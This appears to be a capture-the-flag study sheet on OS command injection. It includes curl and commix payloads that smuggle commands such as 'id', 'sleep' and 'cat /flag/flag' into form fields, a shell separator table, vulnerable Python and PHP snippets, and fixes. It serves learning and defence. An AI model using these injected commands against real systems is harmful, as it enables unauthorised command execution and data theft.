# OS command injection (CWE-78)

**Signs**: the feature obviously runs a system tool — ping/traceroute/nslookup/whois, backup/tar/zip,
convert/resize, "audit"/"list" a directory, "run diagnostic", log writer, "exec into pod". Output
looks like terminal output. Hint "the answer comes from deeper", "one word splits the line".

Two variants (deck): attacker controls **arguments** of a fixed program (append a command), or the
**program name** itself (command override).

## 1. Confirm
```bash
curl -s -d 'host=127.0.0.1;id'  $T/ping       # uid=... ⇒ injected
curl -s -d 'host=127.0.0.1|id'  $T/ping
curl -s -d 'host=$(id)'         $T/ping
curl -s -d 'host=`id`'          $T/ping
curl -s --data-urlencode $'host=127.0.0.1\nid' $T/ping     # newline
curl -s -d 'host=127.0.0.1;sleep 5' $T/ping -w '%{time_total}\n'   # blind: timing
```
Forms send `+` as space; with `curl -d` encode `;`=`%3b`, `&`=`%26`, `|`=`%7c`, newline=`%0a`
or use `--data-urlencode`.

**Standard tool**: commix tries every separator for you and runs your command:
```bash
commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch --os-cmd "cat /flag/flag"
```
Burp Intruder / ffuf with `wordlists/fuzz/cmdi-quick.txt` on the field also shows which separator
works. More: [tools/commix.md](../tools/commix.md).

## 2. Separators & substitution (bash/sh)

| Syntax | Runs second command… |
|---|---|
| `a; b` | always |
| `a && b` | if a succeeds |
| `a \|\| b` | if a fails |
| `a \| b` | b gets a's output (b's output shown) |
| `a`<newline>`b` | always (`%0a`) |
| `` `b` `` / `$(b)` | inline substitution — works **inside** quotes `"..."` and in the middle of an argument |
| `a & b` | a in background, b runs |

Windows `cmd.exe`: `&`, `&&`, `|`, `||`, `%VAR%`, `^` escape. PowerShell: `;`, `$(...)`.

## 3. Read the flag
```bash
host=x;cat /flag/flag
host=x;cat /flag*;ls -la /;env
dir=catalog; cat /flag/flag           # argument of tar
requester=x$(cat /flag/flag)          # substitution into a log line
```
If output isn't shown → [cmdi-blind-oob](cmdi-blind-oob.md). Filter in the way →
[cmdi-filter-bypass](cmdi-filter-bypass.md). Want a shell → [reverse-shells](../11-post-exploitation/reverse-shells.md).

## Exec APIs / function platforms
"Exec into pod", "deploy function", "run job" features often build `sh -c "<body or args>"`.
- The *pod/name* is allow-listed, the **command isn't** → put your command in `args`.
- A "function body" is literally the shell command; the "input" is piped to it.
- Isolation claims are UI copy: same uid ⇒ same file access.

Seen in: `inj1` (ping `;`), `inj5` (tar dir `;`), `inj7` (`$()` in log), `inj13` (exec `args`/function
body, word `flag` filtered → octal printf), DVWA "Command Injection", bWAPP "OS Command Injection".

## Why it happens
The app builds a **shell command string** with user input and runs it through a shell
(`system`, `popen`, `shell=True`, `exec("sh -c …")`). The shell treats `;`, `|`, `&&`, `$( )`,
backticks and newlines as "end this command, run another", so data becomes commands.
```python
os.system("ping -c 1 " + request.form["host"])          # host = "127.0.0.1;cat /flag/flag"
```
```php
echo shell_exec("tar czf /tmp/b.tgz " . $_POST['dir']);
```

## Fix
```python
subprocess.run(f"ping -c 1 {host}", shell=True)                 # vulnerable: a shell parses host
subprocess.run(["ping", "-c", "1", "--", host], shell=False)    # fixed: host is one argument, no shell
```
- Validate the **shape** with an allowlist (`^[a-zA-Z0-9.-]{1,253}$` for a hostname, an IP parser).
- Better: use a library instead of a program (Python `socket`, `tarfile`, `shutil`).
- Run with least privilege (no access to `/flag`, read-only FS).

**Explain it (exam)**: "OS command injection (CWE-78): the host field is interpolated into a shell
command (`sh -c "ping -c 1 <host>"`), so `;` ends ping and runs our command. Fix: no shell (argument
array), strict allowlist validation of the hostname."
